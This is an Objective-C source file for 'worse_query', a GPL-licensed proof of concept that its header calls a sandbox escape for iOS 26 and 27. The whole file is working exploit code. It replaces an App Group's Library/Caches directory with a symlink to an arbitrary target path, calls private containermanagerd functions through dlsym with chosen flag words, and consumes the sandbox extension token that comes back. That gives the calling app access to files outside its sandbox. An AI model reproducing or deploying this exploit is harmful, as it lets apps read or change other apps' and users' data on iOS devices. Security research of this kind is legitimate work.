//
//  worse_query.m
//  worse_query
//
//  Created by Taj C on 8/20/26.
//

/*
     worse_query - A sandbox escape PoC for iOS 26 and 27, again.
     Copyright (C) 2026 Taj C (forcequit)

     This program is free software: you can redistribute it and/or modify
     it under the terms of the GNU General Public License as published by
     the Free Software Foundation, either version 3 of the License, or
     (at your option) any later version.

     This program is distributed in the hope that it will be useful,
     but WITHOUT ANY WARRANTY; without even the implied warranty of
     MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
     GNU General Public License for more details.

     You should have received a copy of the GNU General Public License
     along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

#import <Foundation/Foundation.h>
#include <dlfcn.h>
#include <stdlib.h>
#include <xpc/xpc.h>
#include <sys/stat.h>
#include <errno.h>
#include "worse_query.h"

/// Selects which containermanagerd flag word to use.
///
/// Historically this was a bool (`alt_flags`). As of v8.1 the Swift side
/// walks multiple variants per attempt and passes the concrete word here.
/// Values:
///   0  -> standard word (0x0000008000000000)
///   1  -> extended word (0x0000000800000000), used on iOS 26
///   2  -> legacy word  (0x0000004000000000), safety net for iOS 16/17
/// The default remains 0/1 for callers still using the bool.
#define WQ_FLAG_STANDARD 0
#define WQ_FLAG_EXTENDED 1
#define WQ_FLAG_LEGACY   2

typedef void *(*container_query_create_fn)(void);
typedef void (*container_query_set_class_fn)(void *, uint64_t);
typedef void (*container_query_set_identifiers_fn)(void *, xpc_object_t);
typedef void (*container_query_set_flags_fn)(void *, uint64_t);
typedef void (*container_query_set_part_fn)(void *, uint64_t);
typedef void *(*container_query_get_single_result_fn)(void *);
typedef void (*container_query_free_fn)(void *);
typedef char *(*container_copy_sandbox_token_fn)(void *);
typedef int64_t (*sandbox_extension_consume_fn)(const char *);
typedef int (*sandbox_extension_release_fn)(int64_t);

// Remove symlink and recreate Caches directory
static void clean_symlink(NSString *group) {
    if (group != NULL) {
        NSFileManager *files = [NSFileManager defaultManager];
        NSURL *groupRoot = [files containerURLForSecurityApplicationGroupIdentifier: group];
        if (groupRoot) {
            NSURL *caches = [groupRoot URLByAppendingPathComponent: @"Library/Caches"];
            [files removeItemAtURL: caches error: nil];
            [files createDirectoryAtURL: caches withIntermediateDirectories: false attributes: nil error: nil];
        }
    }
    return;
}

static void clean_symlink_at_path(NSString *caches) {
    if (caches != NULL) {
        NSFileManager *files = [NSFileManager defaultManager];
        [files removeItemAtPath: caches error: nil];
        [files createDirectoryAtPath: [caches stringByDeletingLastPathComponent] withIntermediateDirectories: YES attributes: nil error: nil];
    }
}

// So, who's ready for round two?
int64_t worse_query(NSString *target, NSString *group, bool alt_flags, bool create_dir) {
    // Map the legacy bool API to the concrete flag word. Newer callers
    // that link against this symbol still use the bool; v8.1 calls this
    // via an overload below that can pass the legacy word.
    int flag_mode = alt_flags ? WQ_FLAG_EXTENDED : WQ_FLAG_STANDARD;
    return worse_query_with_flags(target, group, flag_mode, create_dir);
}

// Internal implementation that accepts a concrete flag-mode selector.
int64_t worse_query_with_flags(NSString *target, NSString *group, int flag_mode, bool create_dir) {
    if (flag_mode != WQ_FLAG_STANDARD && flag_mode != WQ_FLAG_EXTENDED && flag_mode != WQ_FLAG_LEGACY) {
        flag_mode = WQ_FLAG_STANDARD;
    }
    
    // Check if the target exists (ignore EACCES/EPERM when Seatbelt blocks un-granted parent container)
    if (!create_dir) {
        struct stat st;
        if (lstat(target.fileSystemRepresentation, &st) != 0 && errno == ENOENT) return -255; // Nothing exists at this path, and create_dir is false
    }
    
    // Get the App Group's path
    // An App Group identifier you control is required for this
    NSFileManager *files = [NSFileManager defaultManager];
    NSURL *groupRoot = [files containerURLForSecurityApplicationGroupIdentifier: group];
    
    // Fallback: if `group` is actually a writable directory path (e.g. the
    // app's own Documents directory when no App Group is available), use it
    // directly instead of treating it as an App Group identifier.
    NSString *caches = nil;
    if (groupRoot) {
        caches = [[groupRoot URLByAppendingPathComponent: @"Library/Caches"] path];
    } else if ([files fileExistsAtPath: group]) {
        caches = [group stringByAppendingPathComponent: @".worse_query_caches"];
    }
    
    if (!caches) return -1; // App Group doesn't exist or we can't access it
    
    // Resolve functions
    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!mgr) return -2; // dlopen failed?
    
    container_query_create_fn query_create = (container_query_create_fn)dlsym(mgr, "container_query_create");
    container_query_set_class_fn query_set_class = (container_query_set_class_fn)dlsym(mgr, "container_query_set_class");
    container_query_set_identifiers_fn query_set_group_identifiers = (container_query_set_identifiers_fn)dlsym(mgr, "container_query_set_group_identifiers");
    container_query_set_flags_fn query_set_flags = (container_query_set_flags_fn)dlsym(mgr, "container_query_operation_set_flags");
    container_query_set_part_fn query_set_part = (container_query_set_part_fn)dlsym(mgr, "container_query_operation_set_part");
    container_query_get_single_result_fn query_get_single_result = (container_query_get_single_result_fn)dlsym(mgr, "container_query_get_single_result");
    container_query_free_fn query_free = (container_query_free_fn)dlsym(mgr, "container_query_free");
    container_copy_sandbox_token_fn copy_sandbox_token = (container_copy_sandbox_token_fn)dlsym(mgr, "container_copy_sandbox_token");
    sandbox_extension_consume_fn consume_extension = (sandbox_extension_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    if (!query_create || !query_set_class || !query_set_group_identifiers || !query_set_flags || !query_set_part || !query_get_single_result || !query_free || !copy_sandbox_token || !consume_extension) {
        dlclose(mgr);
        return -2; // Failed to resolve a function (unsupported OS)
    }
    
    // Create query
    void *query = query_create();
    if (!query) {
        dlclose(mgr);
        return -3; // Failed to create query
    }
    
    // Set up query
    xpc_object_t identifier;
    query_set_class(query, 7); // We're only using class 7 here (appGroup), which goes to containermanagerd
    identifier = xpc_string_create(group.UTF8String);
    query_set_group_identifiers(query, identifier);
    query_set_part(query, 3); // The query's part sets our base path, part 3 is Library/Caches
    
    uint64_t flag_word;
    switch (flag_mode) {
        case WQ_FLAG_EXTENDED: flag_word = 0x0000000800000000ULL; break;
        case WQ_FLAG_LEGACY:   flag_word = 0x0000004000000000ULL; break;
        default:               flag_word = 0x0000008000000000ULL; break;
    }
    query_set_flags(query, flag_word);
    
    // Set up symlink
    [files removeItemAtPath: caches error: nil];
    // The parent Library/ may not exist yet inside a fresh group
    // container; without it the symlink fails even when the container
    // itself is writable.
    [files createDirectoryAtPath: [caches stringByDeletingLastPathComponent] withIntermediateDirectories: YES attributes: nil error: nil];
    if ([files createSymbolicLinkAtPath: caches withDestinationPath: target error: nil] == false) {
        dlclose(mgr);
        return -4; // Failed to create symlink
    }
    
    // Send our query over
    void *result = query_get_single_result(query);
    if (!result) {
        query_free(query);
        dlclose(mgr);
        clean_symlink_at_path(caches);
        return -5; // Query rejected by containermanagerd
    }
    char *token = copy_sandbox_token(result);
    if (!token) {
        query_free(query);
        dlclose(mgr);
        clean_symlink_at_path(caches);
        return -6; // Kernel refused to issue a sandbox extension
    }
    
    // Consume sandbox extension and clean up
    int64_t handle = consume_extension(token);
    query_free(query);
    free(token);
    dlclose(mgr);
    clean_symlink_at_path(caches);
    
    return handle;
}

// Kept for source compatibility — older callers still compile.
int64_t worse_query_legacy(NSString *target, NSString *group, bool alt_flags, bool create_dir) {
    return worse_query(target, group, alt_flags, create_dir);
}

// You should probably call this when you're done
void worse_query_release(int64_t handle) {
    if (handle < 0) return;
    sandbox_extension_release_fn release_extension = (sandbox_extension_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    if (release_extension) release_extension(handle);
}
